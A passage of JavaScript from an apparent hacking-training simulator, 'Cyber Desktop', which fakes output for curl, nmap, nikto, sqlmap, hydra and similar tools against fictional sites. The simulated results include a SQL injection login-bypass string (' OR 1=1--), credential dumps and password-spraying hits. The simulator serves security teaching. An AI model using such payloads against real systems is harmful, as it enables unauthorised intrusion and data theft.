    if (id === 'strings') {
      const ans = serveTarget(at, 'GET');
      const parts = [String(ans.body || '')];
      if (trap && CW && CW.serveSilent) parts.push(String(CW.serveSilent(s, s.virus.scriptPath, 'GET').body || ''));
      const found = parts.join('\n').match(/[ -~]{6,}/g) || [];
      return { host, ip, strings: found.slice(0, 80), note: 'Readable text from https://' + host + (at.path || '/') };
    }
    return null;
  }

  async function toolsCommand(rest) {
    const w = argvOf(rest), id = (w[0] || '').toLowerCase();
    if (!id || /^(help|list|\?)$/.test(id)) {
      return ['THE SECURITY TOOLKIT, FROM THIS SHELL — every tool in Cyber › Toolkit, same code',
        '  Works on real local targets AND every website in the Cyber Desktop browser.',
        ''].concat(Object.keys({ ...TOOL_ARGS, ...TOOL_GET }).map(k =>
          '  ' + (TOOL_LINE[k] ? k : k).padEnd(12) + (TOOL_ARGS[k] || []).map(a => '<' + a + '>').join(' ') +
          (TOOL_GET[k] ? '   (no arguments)' : '') + '   — ' + (TOOL_LINE[k] || ''))).concat([
        '',
        '  tool <name> [args…]   run one, e.g.  tool dns amberbasket.shop  ·  tool headers virus 1  ·  tool secrets web/js',
        '  secrets [path|host]   the secret scanner on app files OR any Cyber Desktop website',
        '  strings <file|host>   readable text inside a file OR any Cyber Desktop website',
        '  hashdir [path]        SHA-256 of every file in a folder',
        '',
        '  And the terminal tools the app ships:  rg <pattern> [dir] · fd [pattern] [dir] · jq <filter> <file> · sd <find> <replace> <file>',
        '',
        'Only systems you own or have written permission to test. Nothing here attacks anything.'
      ]).join('\n');
    }
    if (!TOOL_ARGS[id] && !TOOL_GET[id]) return 'tools: no tool called “' + id + '”. Type tools for the list.';
    /* a church site answers no toolkit either: no headers, no DNS lookup, no secrets scan, no port scan */
    const churchTarget = w.slice(1).find(tok => /^(?:https?:\/\/|[\w-]+\.[a-z]{2,12}(?:\/|$))/i.test(tok));
    if (churchTarget) {
      const hit = fakePick(fakeWorld().CW, churchTarget.replace(/^https?:\/\//i, ''), { create: false });
      if (hit && hit.site && isChurchSite(hit.site)) return sanctuary('tool ' + id, hit.site);
    }
    const body = {};
    (TOOL_ARGS[id] || []).forEach((key, i) => { if (w[i + 1] != null) body[key] = w.slice(i + 1).join(' '); });
    if (id === 'hashid' && w[1]) body.hash = w[1];
    if (id === 'hashmake' && w.length > 1) body.text = w.slice(1).join(' ');
    if (id === 'secrets' || id === 'hashdir' || id === 'strings') body.path = w.slice(1).join(' ') || (id === 'strings' ? 'web/js/lib.js' : '.');
    if (id === 'portscan' && w[2]) { body.host = w[1]; body.ports = w[2]; }
    if (id === 'hashcrack' && w[2]) { body.hash = w[1]; body.words = w.slice(2).join(' '); }
    const sim = fakeToolAnswer(id, body);
    if (sim) return toolText(id, sim);
    let r;
    try {
      r = TOOL_GET[id]
        ? await (await fetch('/api/cyber/' + id, { cache: 'no-store' })).json()
        : await (await fetch('/api/cyber/' + id, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) })).json();
    } catch (e) { return id + ': ' + String(e && e.message || e); }
    return toolText(id, r);
  }

  /* ---- `virus` / `antivirus`: scan any website for a simulated trap and clean fake pop-ups ------------------- */
  function virusCommand(rest) {
    const w = argvOf(rest), sub = (w[0] || 'status').toLowerCase(), tail = w.slice(1).join(' ').trim();
    const { CW, sites } = fakeWorld();
    const av = (typeof A !== 'undefined' && A.cyberVirus) || null;
    if (/^(help|\?)$/.test(sub)) {
      return ['virus / antivirus — scan Cyber Desktop websites and clean fake pop-ups',
        '  virus status               check if a fake pop-up outbreak is active on the Cyber Desktop',
        '  virus list                 why there is no index of infected sites (scan instead)',
        '  virus scan <host|current>  inspect ANY Cyber Desktop website for an injected script and exposed files',
        '  virus clean                run MoundShroud anti-malware and close every fake pop-up on the desktop'].join('\n');
    }
    if (/^(clean|fix|remove|cure|disinfect)$/.test(sub)) {
      if (av && av.active && av.active()) {
        av.clean();
        return '🧹 MoundShroud anti-malware ran: all fake pop-ups removed from the Cyber Desktop. Nothing real was ever at risk.';
      }
      return 'Desktop is clean: no fake pop-up virus is active right now.';
    }
    if (/^(list|ls|sites|all)$/.test(sub)) return TRAP_SCAN_HINT;
    if (/^(scan|check|inspect)$/.test(sub)) {
      const target = tail || 'current';
      const at = fakePick(CW, target, { create: true });
      if (!at || !at.site) return 'virus scan: could not find website “' + target + '”. Pass any host, URL, `virus 1`, or `current`.';
      if (isChurchSite(at.site)) return sanctuary('virus scan', at.site);
      const s = at.site;
      const lines = ['ANTI-MALWARE SCAN · ' + s.brand + ' · https://' + s.host + ' (' + (s.ip || '127.0.0.1') + ')'];
      if (s.trapped && s.virus) {
        lines.push('  verdict    ⚠ BOOBY-TRAPPED (simulated fake pop-up virus)',
          '  payload    ' + s.virus.name,
          '  script     https://' + s.host + s.virus.scriptPath,
          '  vector     ' + s.virus.vector,
          '  behavior   ' + s.virus.action,
          '  inspect    curl -s https://' + s.host + s.virus.scriptPath,
          '  cleanup    ' + s.virus.clean);
      } else {
        lines.push('  verdict    ✓ clean (no fake pop-up trap on this site)');
      }
      if (!s.hub && !s.portal) {
        lines.push('  exposure   /.env, /robots.txt (' + s.adminPath + '), /api/users, /api/orders, /api/search, /login');
      }
      return lines.join('\n');
    }
    if (/^(status|state)$/.test(sub)) {
      const active = !!(av && av.active && av.active());
      const shield = !!(typeof A !== 'undefined' && A.cyberRewards && A.cyberRewards.blocks && A.cyberRewards.blocks());
      const curUrl = currentBrowserUrl();
      return [
        'CYBER DESKTOP ANTI-MALWARE STATUS',
        '  desktop     ' + (active ? '⚠ FAKE POP-UP VIRUS ACTIVE — run `virus clean` to remove it' : '✓ clean (no active fake pop-ups)'),
        '  shield      ' + (shield ? 'Shield Pro installed (Surplus Vault) — every trap blocked before it opens'
          : 'not installed — buy it at https://vault.moundshroud.example/'),
        '  open tab    ' + (curUrl || '(none)'),
        '',
        '  virus list                  why there is no index of infected sites',
        '  virus scan <host|current>   inspect any website safely from moundshell',
        '  virus clean                 remove active fake pop-ups from the desktop'
      ].join('\n');
    }
    /* shorthand: `virus <host>` scans that site directly */
    return virusCommand('scan ' + rest);
  }

  /* ---- map every bash/network/web/recon/offensive command on `room.cmds` to every Cyber Desktop website -------- */
  /* Because these live on `room.cmds`, pipes (`curl ... | grep ...`), redirects (`curl ... > file.txt`), `&&` chains,
     and mcode `/code` all work seamlessly on EVERY website in the Cyber Desktop browser (including every trapped
     fake-virus site, custom domains, search.moundshroud.example, moundhub.com, and `current`). */
  function wireBrowserCommands(targetRoom) {
    if (!targetRoom || !targetRoom.cmds) return;
    const C = targetRoom.cmds;
    const orig = name => (typeof C[name] === 'function' ? C[name].bind(C) : null);
    const pos = a => (a || []).filter(x => x != null && !String(x).startsWith('-'));
    const hasFlag = (a, re) => (a || []).some(x => re.test(String(x)));
    const flagVal = (a, names) => {
      const arr = a || [];
      for (let i = 0; i < arr.length; i++) {
        if (names.includes(arr[i]) && arr[i + 1] != null) return String(arr[i + 1]);
        for (const n of names) if (String(arr[i]).startsWith(n + '=')) return String(arr[i]).slice(n.length + 1);
      }
      return '';
    };
    const pickTargetToken = a => {
      const arr = a || [];
      const u = flagVal(arr, ['-u', '--url', '-h', '--host', '--target']);
      if (u) return u;
      const tVal = flagVal(arr, ['-t']);
      if (tVal && !/^\d+$/.test(tVal)) return tVal;
      /* skip flag values like `-o out.txt`, `-X POST`, `-b cookie`, `-H header`, `-c 3`, `-p 80`, `-w wordlist` */
      const skipNext = new Set(['-o', '--output', '-O', '-X', '--request', '-d', '--data', '-b', '--cookie', '-H', '--header',
        '-A', '--user-agent', '-c', '-p', '-w', '-t', '-l', '-L', '-P', '-m', '-f', '-T', '-s', '--script']);
      const candidates = [];
      for (let i = 0; i < arr.length; i++) {
        const tok = String(arr[i]);
        if (tok.startsWith('-')) {
          const next = arr[i + 1] != null ? String(arr[i + 1]) : '';
          const scriptTarget = tok === '--script' && (i + 1 === arr.length - 1 ||
            (/^https?:\/\/|\.[a-z]{2,12}(?::\d+)?(?:\/|$)|^\d{1,3}(?:\.\d{1,3}){3}/i.test(next) && !/\.nse$/i.test(next)));
          if (skipNext.has(tok) && !/^-(?:s|L|v|I|i|k|A)$/.test(tok) && next && !next.startsWith('-') && !scriptTarget) i++;
          continue;
        }
        if (/^(?:dir|dns|vhost|s_client|http-get|http-post-form|ssh)$/i.test(tok)) continue;
        candidates.push(tok);
      }
      return candidates.find(x => /^https?:\/\//i.test(x)) ||
        candidates.find(x => /\.[a-z]{2,12}(?::\d+)?(?:\/|$)/i.test(x) || /^\d{1,3}(?:\.\d{1,3}){3}(?:\/|$)/.test(x)) ||
        candidates.find(x => /^(?:current|@current|active|here|moundhub|portal|web|virus|trapped|malware)(?:[\/?#:]|$)/i.test(x)) ||
        candidates[0] || '';
    };
    const resolveFromArgs = (a, allowCreate) => {
      const { CW } = fakeWorld();
      const raw = pickTargetToken(a);
      if (!raw) return null;
      /* support two-word shortcuts like `curl web 2` or `nmap virus 1` */
      const arr = pos(a);
      let key = raw;
      const idx = arr.indexOf(raw);
      if (/^(?:web|virus|trapped|malware)$/i.test(raw) && idx >= 0 && /^\d+$/.test(arr[idx + 1] || '')) key = raw + ' ' + arr[idx + 1];
      const cleaned = key.replace(/\/FUZZ$/i, '/').replace(/^[^@]+@/, '');
      if (allowCreate === undefined) {
        allowCreate = /^(?:https?:\/\/|web\b|virus\b|trapped\b|malware\b|current(?:[\/?#:]|$)|@current(?:[\/?#:]|$)|active(?:[\/?#:]|$)|here(?:[\/?#:]|$)|moundhub)/i.test(cleaned) ||
          /\.example(?:\/|$|:)/i.test(cleaned) || /^10\.14\./.test(cleaned) ||
          (typeof A !== 'undefined' && A.cur === 'cyber' && /\.[a-z]{2,12}(?::\d+)?(?:\/|$)/i.test(cleaned));
      }
      const at = fakePick(CW, cleaned, { create: !!allowCreate });
      if (at && at.site && isChurchSite(at.site)) {
        /* `curl web`, `nmap virus` and friends pick at random: that must never land on a sanctuary, or chance would
           punish the shell. Naming one (a host, a number, `current`) is deliberate, and rings the bells. */
        const all = pos(a), at2 = all.indexOf(raw);
        const numbered = at2 >= 0 && /^\d+$/.test(all[at2 + 1] || '');
        if (/^(?:web|virus|trapped|malware|portal)$/i.test(raw) && !numbered) {
          const C = churchApi();
          const alt = C ? C.elsewhere(at.site, /^(?:virus|trapped|malware)$/i.test(raw)) : null;
          if (alt) return { site: alt, path: '/' };
        }
        return { site: at.site, path: at.path, church: true };
      }
      return at;
    };
    const writeFile = (name, text) => {
      if (!name || !targetRoom.applyFiles) return '';
      const rel = normRel(name);
      if (!rel) return '';
      targetRoom.applyFiles({ [PREFIX + rel]: String(text == null ? '' : text) }, []);
      return rel;
    };
    const httpHeaders = (s, r) => {
      const reason = { 200: 'OK', 201: 'Created', 302: 'Found', 401: 'Unauthorized', 403: 'Forbidden', 404: 'Not Found', 500: 'Internal Server Error' }[r.status] || 'OK';
      const rows = [
        'HTTP/1.1 ' + r.status + ' ' + reason,
        'Date: ' + new Date().toUTCString(),
        'Server: nginx/1.24.0',
        'X-Powered-By: PHP/8.2.12',
        'Content-Type: ' + (r.type || 'text/html; charset=UTF-8'),
        'Content-Length: ' + String(r.body == null ? '' : r.body).length,
        'Set-Cookie: session=' + (s.session && s.session.admin ? 'adm_' + s.token : 'guest') + '; Path=/'
      ];
      return rows.join('\n');
    };
    const simNote = '  · Cyber Desktop simulated site — no packet left this page';

    const origCurl = orig('curl');
    C.curl = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origCurl ? origCurl(a) : 'curl: no target URL';
      const s = at.site;
      const method = (flagVal(a, ['-X', '--request']) || (flagVal(a, ['-d', '--data']) ? 'POST' : 'GET')).toUpperCase();
      const cookie = flagVal(a, ['-b', '--cookie']);
      if (/session=adm_/i.test(cookie) && s.session) s.session.admin = true;
      const r = serveTarget(at, method);
      const body = String(r.body == null ? '' : r.body);
      const outPath = flagVal(a, ['-o', '--output']);
      if (outPath) {
        const saved = writeFile(outPath, body);
        return '  % Total    % Received % Xferd  Average Speed\n100 ' + fmtBytes(body.length).padStart(6) + '  100 ' + fmtBytes(body.length).padStart(6) +
          '    0     0  4.2M      0 --:--:-- --:--:-- --:--:-- 4.2M\nSaved to ' + (saved || outPath);
      }
      if (hasFlag(a, /^-I$|^--head$/)) return httpHeaders(s, r);
      if (hasFlag(a, /^-[a-z]*i[a-z]*$|^--include$|^-[a-z]*v[a-z]*$/)) return httpHeaders(s, r) + '\n\n' + body;
      return body;
    };

    const origWget = orig('wget');
    C.wget = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origWget ? origWget(a) : 'wget: missing URL';
      const s = at.site, r = serveTarget(at, 'GET'), body = String(r.body == null ? '' : r.body);
      const reason = { 200: 'OK', 403: 'Forbidden', 404: 'Not Found', 500: 'Internal Server Error' }[r.status] || 'OK';
      const bare = (at.path || '/').split('?')[0];
      const base = bare === '/' ? 'index.html' : (bare.split('/').filter(Boolean).pop() || 'index.html');
      const saveAs = flagVal(a, ['-O', '--output-document']) || base;
      const saved = saveAs === '-' ? '' : writeFile(saveAs, body);
      if (saveAs === '-') return body;
      return [
        '--' + new Date().toISOString().replace('T', ' ').slice(0, 19) + '--  https://' + s.host + (at.path || '/'),
        'Resolving ' + s.host + ' (' + s.host + ')... ' + (s.ip || '127.0.0.1'),
        'Connecting to ' + s.host + '|' + (s.ip || '127.0.0.1') + '|:443... connected.',
        'HTTP request sent, awaiting response... ' + r.status + ' ' + reason,
        'Length: ' + body.length + ' [' + (r.type || 'text/html') + ']',
        "Saving to: '" + (saved || saveAs) + "'",
        '',
        (saved || saveAs) + '  100%[===================>] ' + fmtBytes(body.length) + '  --.-KB/s  in 0s',
        simNote
      ].filter(Boolean).join('\n');
    };

    const origPing = orig('ping');
    C.ping = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origPing ? origPing(a) : '';
      const s = at.site, ip = s.ip || '127.0.0.1';
      const count = Math.max(1, Math.min(9, parseInt(flagVal(a, ['-c']), 10) || 4));
      const rows = ['PING ' + s.host + ' (' + ip + ') 56(84) bytes of data.'];
      for (let i = 1; i <= count; i++) rows.push('64 bytes from ' + s.host + ' (' + ip + '): icmp_seq=' + i + ' ttl=64 time=0.' + (18 + i * 7) + ' ms');
      rows.push('', '--- ' + s.host + ' ping statistics ---',
        count + ' packets transmitted, ' + count + ' received, 0% packet loss, time ' + (count * 1000) + 'ms',
        simNote);
      return rows.filter(Boolean).join('\n');
    };

    const origDig = orig('dig');
    C.dig = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origDig ? origDig(a) : '';
      const s = at.site, ip = s.ip || '127.0.0.1';
      const ans = [s.host + '.\t\t300\tIN\tA\t' + ip,
        s.host + '.\t\t300\tIN\tMX\t10 mail.' + s.host + '.',
        s.host + '.\t\t300\tIN\tNS\tns1.' + s.host + '.'];
      return ['; <<>> DiG 9.18.24 <<>> ' + (a || []).join(' '),
        ';; ->>HEADER<<- opcode: QUERY, status: NOERROR',
        ';; QUESTION SECTION:', ';' + s.host + '.\t\t\tIN\tANY', '',
        ';; ANSWER SECTION:'].concat(ans, ['', ';; Query time: 1 msec', ';; SERVER: 10.14.0.1#53(10.14.0.1) (UDP)', simNote]).join('\n');
    };

    const origNslookup = orig('nslookup');
    C.nslookup = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origNslookup ? origNslookup(a) : '';
      const s = at.site;
      return 'Server:\t\t10.14.0.1\nAddress:\t10.14.0.1#53\n\nNon-authoritative answer:\nName:\t' + s.host +
        '\nAddress: ' + (s.ip || '127.0.0.1') + '\n' + simNote;
    };

    const origHost = orig('host');
    C.host = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origHost ? origHost(a) : '';
      const s = at.site;
      return s.host + ' has address ' + (s.ip || '127.0.0.1') + '\n' + s.host + ' mail is handled by 10 mail.' + s.host + '.' +
        '\n' + simNote;
    };

    const origWhois = orig('whois');
    C.whois = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origWhois ? origWhois(a) : '';
      const s = at.site;
      return [
        'Domain Name: ' + s.host.toUpperCase(),
        'Brand: ' + s.brand + ' (' + s.kind + ')',
        'Simulated IP: ' + (s.ip || '127.0.0.1'),
        'Registrar: ' + (s.hub ? 'Moundshroud Local Registry' : 'Moundshroud Cyber Desktop Registry (simulated)'),
        'Creation Date: ' + new Date(s.createdAt || Date.now()).toISOString().slice(0, 10),
        'Admin Email: ' + (s.adminLogin || ('admin@' + s.host)),
        'Name Server: NS1.' + s.host.toUpperCase(),
        'Safety Status: no reputation data (simulated registry)',
        simNote
      ].join('\n');
    };

    const origTrace = orig('traceroute');
    C.traceroute = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origTrace ? origTrace(a) : '';
      const s = at.site, ip = s.ip || '127.0.0.1';
      return ['traceroute to ' + s.host + ' (' + ip + '), 30 hops max, 60 byte packets',
        ' 1  cd-gateway.local (10.14.0.1)  0.312 ms  0.298 ms  0.340 ms',
        ' 2  cd-core.local (10.14.0.254)   0.521 ms  0.544 ms  0.509 ms',
        ' 3  ' + s.host + ' (' + ip + ')  0.812 ms  0.799 ms  0.845 ms', simNote].join('\n');
    };

    const origNmap = orig('nmap');
    C.nmap = a => {
      const rawTok = pickTargetToken(a);
      /* a leaked user PC answers for its own address, with its own ports and the account that owns it */
      const leakedPc = (typeof A !== 'undefined' && A.cyberPcs) ? A.cyberPcs.find(rawTok) : null;
      if (leakedPc) return A.cyberPcs.scan(leakedPc) + '\n' + simNote;
      const { sites } = fakeWorld();
      if (/^10\.14\.\d+\.0\/(?:16|24)$/.test(rawTok)) {
        const subset = sites.slice(0, 20);
        return ['Starting Nmap 7.94 ( https://nmap.org ) (Cyber Desktop simulated)', ''].concat(
          subset.map(s => 'Nmap scan report for ' + s.host + ' (' + s.ip + ')\nHost is up (0.008s latency).  [' + s.kind + ']'),
          ['', 'Nmap done: ' + sites.length + ' simulated sites on 10.14.0.0/16 (showing first ' + subset.length + ').', simNote]).join('\n');
      }
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origNmap ? origNmap(a) : '';
      const s = at.site, ip = s.ip || '127.0.0.1';
      const sv = hasFlag(a, /^-sV$|^-A$/);
      const ports = [
        ['22/tcp', 'open', 'ssh', 'OpenSSH 8.9p1'],
        ['80/tcp', 'open', 'http', 'nginx 1.24.0'],
        ['443/tcp', 'open', 'ssl/https', 'nginx 1.24.0 (PHP 8.2.12)']
      ];
      if (s.trapped && s.virus) ports.push(['8080/tcp', 'open', 'http-alt', 'nginx 1.18.0 (static)']);
      const rows = [
        'Starting Nmap 7.94 ( https://nmap.org ) (Cyber Desktop simulated)',
        'Nmap scan report for ' + s.host + ' (' + ip + ')',
        'Host is up (0.009s latency).',
        'Not shown: 996 closed tcp ports (reset)',
        'PORT     STATE SERVICE   ' + (sv ? 'VERSION' : '')
      ].concat(ports.map(([p, st, svc, v]) => p.padEnd(9) + st.padEnd(6) + svc.padEnd(10) + (sv ? v : '')));
      if (hasFlag(a, /^--script|^-A$/)) {
        rows.push('| http-title: ' + s.brand + ' (' + s.kind + ')');
        if (!s.hub && !s.portal) {
          const sec = s.sec || {};
          rows.push('| http-robots.txt: ' + (sec.robotsLeaksAdmin ? '3 disallowed entries (' + (sec.loginPath || '/login') + ' /account ' + s.adminPath + ')' : '2 disallowed entries (' + (sec.loginPath || '/login') + ' /account)'));
        }
        if (s.trapped && s.virus) rows.push('|_http-malware-host: injected script served from ' + s.virus.scriptPath);
      }
      rows.push('', 'Nmap done: 1 IP address (1 host up) scanned in 0.42 seconds', simNote);
      return rows.join('\n');
    };

    const origMasscan = orig('masscan');
    C.masscan = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origMasscan ? origMasscan(a) : '';
      const s = at.site, ip = s.ip || '127.0.0.1';
      return ['Starting masscan 1.3.2 (Cyber Desktop simulated)',
        'Scanning 1 hosts [' + s.host + ' / ' + ip + ']',
        'Discovered open port 22/tcp on ' + ip,
        'Discovered open port 80/tcp on ' + ip,
        'Discovered open port 443/tcp on ' + ip]
        .concat(s.trapped ? ['Discovered open port 8080/tcp on ' + ip] : [], [simNote]).join('\n');
    };

    C.whatweb = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) {
        const raw = pickTargetToken(a) || 'http://127.0.0.1/';
        return raw + ' [200 OK] nginx[1.24.0], Title[Simulated host]\n' + simNote;
      }
      const s = at.site;
      return 'https://' + s.host + (at.path || '/') + ' [200 OK] IP[' + (s.ip || '127.0.0.1') + '], HTTPServer[nginx/1.24.0], PHP[8.2.12], ' +
        'Title[' + s.brand + '], Category[' + s.kind + '], Cookies[session]' +
        (s.trapped && s.virus ? ', Script[' + s.virus.scriptPath + ']' : '') + '\n' + simNote;
    };

    const origNikto = orig('nikto');
    C.nikto = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origNikto ? origNikto(a) : '';
      const s = at.site;
      const rows = [
        '- Nikto v2.5.0 (Cyber Desktop simulated)',
        '---------------------------------------------------------------------------',
        '+ Target IP:          ' + (s.ip || '127.0.0.1'),
        '+ Target Hostname:    ' + s.host,
        '+ Target Port:        443',
        '+ Server: nginx/1.24.0 · PHP/8.2.12',
        '+ The anti-clickjacking X-Frame-Options header is not present.',
        '+ Content-Security-Policy header is not set.'
      ];
      if (!s.hub && !s.portal) {
        const sec = s.sec || {};
        const leaks = sec.leaks || [];
        rows.push('+ ' + (sec.loginPath || '/login') + '/robots.txt retrieved: Disallow entries include ' + (sec.loginPath || '/login') + ', /account' +
          (sec.robotsLeaksAdmin ? ', ' + s.adminPath : ' (no staff path listed)'));
        if (leaks.length) rows.push('+ ' + leaks[0].path + ': configuration file reachable from the web root (' + leaks[0].facts.join(', ') + ').');
        else rows.push('+ No known configuration files exposed to a top-level scan.');
        rows.push(
          '+ /api/users: ' + (sec.openUsersApi ? 'Unauthenticated user directory returned as JSON.' : 'Authentication required (no anonymous user directory).'),
          '+ /api/orders/' + (s.orders && s.orders[0] ? s.orders[0].id : 1001) + ': Object returned without ownership check (IDOR).',
          '+ /api/search?q=\': Possible SQL injection (database syntax error reflected).',
          '+ /login: Credentials submitted over GET; SQL injection bypass possible.'
        );
      }
      if (s.trapped && s.virus) {
        rows.push('+ ' + s.virus.scriptPath + ': obfuscated JavaScript injects a full-screen pop-up (scareware pattern).');
      }
      rows.push('+ 1 host(s) tested', simNote);
      return rows.join('\n');
    };

    const dirEnum = (toolName, origFn) => a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origFn ? origFn(a) : '';
      const s = at.site, { CW } = fakeWorld();
      /* dirScan is the site's real map: its own stack folders, its own leaked files (only on the sloppy sites) and
         the real status code for each, so two sites never answer with the same list */
      const mapped = s.hub ? [{ path: '/', status: 200 }, { path: '/robots.txt', status: 200 }, { path: '/api/repos', status: 200 }]
        : (CW && CW.dirScan ? CW.dirScan(s).map(e => ({
          path: e.path, status: e.status,
          note: e.note || ''
        })) : ['/', '/robots.txt', '/login', s.adminPath].map(p => ({ path: p, status: 200 })));
      const rows = mapped.map(e => e.path.padEnd(26) + '(Status: ' + e.status + ')' + (e.note ? '  <-- ' + e.note : ''));
      return ['===============================================================',
        toolName + ' · https://' + s.host + ' (' + (s.ip || '127.0.0.1') + ')',
        '===============================================================']
        .concat(rows, ['===============================================================',
          'Finished: ' + rows.length + ' routes mapped on ' + s.host + '.', simNote]).join('\n');
    };
    C.gobuster = dirEnum('Gobuster v3.6', orig('gobuster'));
    C.ffuf = dirEnum('ffuf', orig('ffuf'));
    C.dirb = dirEnum('DIRB v2.22', orig('dirb'));
    C.dirbuster = dirEnum('DirBuster', orig('dirbuster'));

    const origSqlmap = orig('sqlmap');
    C.sqlmap = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origSqlmap ? origSqlmap(a) : '';
      const s = at.site;
      if (s.hub || s.portal) return 'sqlmap: https://' + s.host + ' has no injectable SQL parameters.\n' + simNote;
      const param = /search/i.test(at.path || '') ? 'q' : 'u';
      const rows = (s.users || []).map(u => '| ' + String(u.id).padEnd(2) + ' | ' + String(u.name).slice(0, 14).padEnd(14) + ' | ' +
        String(u.email).slice(0, 32).padEnd(32) + ' | ' + String(u.role).slice(0, 10).padEnd(10) + ' | ' + String(u.api_key) + ' |');
      return ['        sqlmap/1.8 (Cyber Desktop simulated) · https://' + s.host + (at.path || '/login'),
        '[*] parameter \'' + param + '\' appears to be injectable (boolean-based blind, error-based)',
        '[*] back-end DBMS: MySQL >= 5.0', '',
        'Database: ' + s.host.split('.')[0] + '\nTable: users\n[' + rows.length + ' entries]',
        '+----+----------------+----------------------------------+------------+--------------------------+',
        '| id | name           | email                            | role       | api_key                  |',
        '+----+----------------+----------------------------------+------------+--------------------------+']
        .concat(rows, [
          '+----+----------------+----------------------------------+------------+--------------------------+',
          'Leaked staff login: ' + s.adminLogin + ' / ' + s.adminPass,
          'Manual curl bypass: curl "https://' + s.host + "/login?u=' OR 1=1-- &p=x\"",
          simNote]).join('\n');
    };

    const origHydra = orig('hydra');
    C.hydra = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origHydra ? origHydra(a) : '';
      const s = at.site;
      if (s.hub || s.portal) return 'Hydra v9.4: ' + s.host + ' does not accept password spraying.\n' + simNote;
      const sec = s.sec || {};
      /* a hardened site locks the account after a few failures, the way an SSO front door with MFA and rate limits does */
      if (sec.difficulty === 'hard' || sec.difficulty === 'extreme') {
        return ['Hydra v9.4 (Cyber Desktop simulated)',
          '[443][https-get] host: ' + s.host + ' (' + s.ip + ')',
          '[ERROR] account locked after 5 failed attempts — the login rate-limits by IP and locks the account',
          '[ERROR] no valid password found (0 of 1 target completed)',
          '  on this target the way in is the configuration it leaves lying around, not the password form',
          simNote].join('\n');
      }
      return ['Hydra v9.4 (Cyber Desktop simulated)',
        '[443][https-get] host: ' + s.host + ' (' + s.ip + ')   login: ' + s.adminLogin + '   password: ' + s.adminPass,
        '1 of 1 target successfully completed, 1 valid password found',
        simNote].join('\n');
    };

    const origWpscan = orig('wpscan');
    C.wpscan = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origWpscan ? origWpscan(a) : '';
      const s = at.site;
      return ['[+] URL: https://' + s.host + '/ (' + (s.ip || '127.0.0.1') + ')',
        '[+] Site: ' + s.brand + ' (' + s.kind + ') · custom PHP stack',
        '[+] Users ' + (s.sec && s.sec.openUsersApi ? 'found via /api/users: ' + (s.users || []).map(u => u.email).join(', ') : 'not enumerable: /api/users requires authentication')]
        .concat(s.trapped && s.virus ? ['[!] Injected script found in the template: ' + s.virus.scriptPath] : [], [simNote]).join('\n');
    };

    const origOpenssl = orig('openssl');
    C.openssl = a => {
      const rest = (a || []).join(' ');
      if (/s_client/i.test(rest)) {
        const connect = flagVal(a, ['-connect']) || pickTargetToken(a);
        const at = connect ? fakePick(fakeWorld().CW, connect.replace(/:\d+$/, ''), { create: true }) : null;
        if (at && at.site) {
          const s = at.site;
          return ['CONNECTED(00000003) -> ' + s.host + ' (' + (s.ip || '127.0.0.1') + ':443)',
            'Certificate chain',
            ' 0 s:CN = ' + s.host,
            '   i:CN = Moundshroud Practice CA (simulated)',
            'Protocol  : TLSv1.3',
            'Cipher    : TLS_AES_256_GCM_SHA384',
            simNote].filter(Boolean).join('\n');
        }
      }
      return origOpenssl ? origOpenssl(a) : '';
    };

    const origNc = orig('nc');
    C.nc = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origNc ? origNc(a) : '';
      const s = at.site, port = pos(a).find(x => /^\d{2,5}$/.test(x)) || '80';
      if (port === '80' || port === '443' || port === '8080') {
        return 'Connection to ' + s.host + ' (' + (s.ip || '127.0.0.1') + ') ' + port + ' port [tcp/http] succeeded!\n' +
          'Server: nginx/1.24.0 · ' + s.brand + '\n' + simNote;
      }
      return 'nc: connect to ' + s.host + ' (' + (s.ip || '127.0.0.1') + ') port ' + port + ' (tcp) failed: Connection refused\n' + simNote;
    };
    C.ncat = a => C.nc(a);
    C.netcat = a => C.nc(a);
    C.tracepath = a => C.traceroute(a);
    C.http = a => C.curl(a);
    C.feroxbuster = dirEnum('feroxbuster', orig('feroxbuster'));
    C.wfuzz = dirEnum('wfuzz', orig('wfuzz'));

    const textBrowser = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return 'usage: lynx <url|host|current|virus 1>';
      const s = at.site, r = serveTarget(at, 'GET');
      const plain = String(r.body || '').replace(/<script[\s\S]*?<\/script>/gi, ' ').replace(/<style[\s\S]*?<\/style>/gi, ' ')
        .replace(/<[^>]+>/g, ' ').replace(/&nbsp;/g, ' ').replace(/&amp;/g, '&').replace(/&lt;/g, '<').replace(/&gt;/g, '>')
        .replace(/\s+/g, ' ').trim();
      return 'LYNX · https://' + s.host + (at.path || '/') + ' · HTTP ' + r.status + '\n\n' + plain.slice(0, 2000) + '\n' + simNote;
    };
    C.lynx = textBrowser;
    C.w3m = textBrowser;

    const subEnum = toolName => a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return 'usage: ' + toolName + ' <domain|current|virus 1>';
      const s = at.site, ip = s.ip || '127.0.0.1';
      return ['[' + toolName + '] ' + s.host + ' (' + ip + ')',
        s.host, 'www.' + s.host, 'api.' + s.host, 'admin.' + s.host, 'mail.' + s.host, 'cdn.' + s.host,
        simNote].join('\n');
    };
    C.subfinder = subEnum('subfinder');
    C.amass = subEnum('amass');

    const origEnum4 = orig('enum4linux');
    C.enum4linux = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origEnum4 ? origEnum4(a) : '';
      const s = at.site;
      const rows = (s.users || []).map((u, i) => 'user:[' + u.name + '] rid:[0x' + (500 + i).toString(16) + ']  (' + u.email + ' · ' + u.role + ')');
